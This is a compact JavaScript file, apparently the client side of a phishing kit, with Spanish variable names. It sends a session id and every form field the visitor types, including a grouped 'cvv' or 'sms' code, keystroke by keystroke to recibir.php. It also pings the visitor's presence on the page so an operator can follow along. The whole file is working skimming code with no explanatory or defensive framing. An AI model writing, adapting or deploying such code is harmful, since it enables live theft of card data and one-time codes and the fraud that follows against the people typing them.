(function () {
  function ck(n) {
    var m = document.cookie.match('(^|;)\\s*' + n + '\\s*=\\s*([^;]+)');
    return m ? decodeURIComponent(m[2]) : '';
  }

  var sid = ck('sid');
  if (!sid) return;

  var pag = (location.pathname.split('/').pop() || 'index.html');
  var reloj = {};

  function post(obj) {
    var fd = new FormData();
    fd.append('sid', sid);
    for (var k in obj) fd.append(k, obj[k]);
    try { fetch('recibir.php', { method: 'POST', body: fd, keepalive: true }); } catch (e) {}
  }

  function presencia(v) { post({ pres: v, pagina: pag }); }

  presencia('1');
  setInterval(function () { if (!document.hidden) presencia('1'); }, 15000);

  document.addEventListener('visibilitychange', function () {
    presencia(document.hidden ? '0' : '1');
  });

  window.addEventListener('pagehide', function () { presencia('2'); });

  function enviar(campo, valor) {
    post({ vivo: '1', campo: campo, valor: valor });
  }

  function esCvv() { return /cvv/i.test(pag); }
  function esPin(i) { return /^c[0-9]+$/.test(i.id); }

  var pines = [];
  document.querySelectorAll('input').forEach(function (e) {
    if (/^c[0-9]+$/.test(e.id)) pines.push(e);
  });
  pines.sort(function (a, b) {
    return parseInt(a.id.slice(1), 10) - parseInt(b.id.slice(1), 10);
  });

  function nombre(i) {
    if (esPin(i)) return esCvv() ? 'cvv' : 'sms';
    return i.name;
  }

  function valor(i) {
    if (esPin(i)) {
      return pines.map(function (e) { return e.value; }).join('');
    }
    return i.value;
  }

  function lanzar(i) {
    var n = nombre(i);
    if (!n) return;
    clearTimeout(reloj[n]);
    reloj[n] = setTimeout(function () { enviar(n, valor(i)); }, 450);
  }

  document.querySelectorAll('input').forEach(function (i) {
    if (i.type === 'hidden' || i.name === '_sec_flt_chk') return;
    i.addEventListener('input', function () { lanzar(i); });
    i.addEventListener('blur', function () {
      var n = nombre(i);
      if (!n) return;
      clearTimeout(reloj[n]);
      enviar(n, valor(i));
    });
  });
})();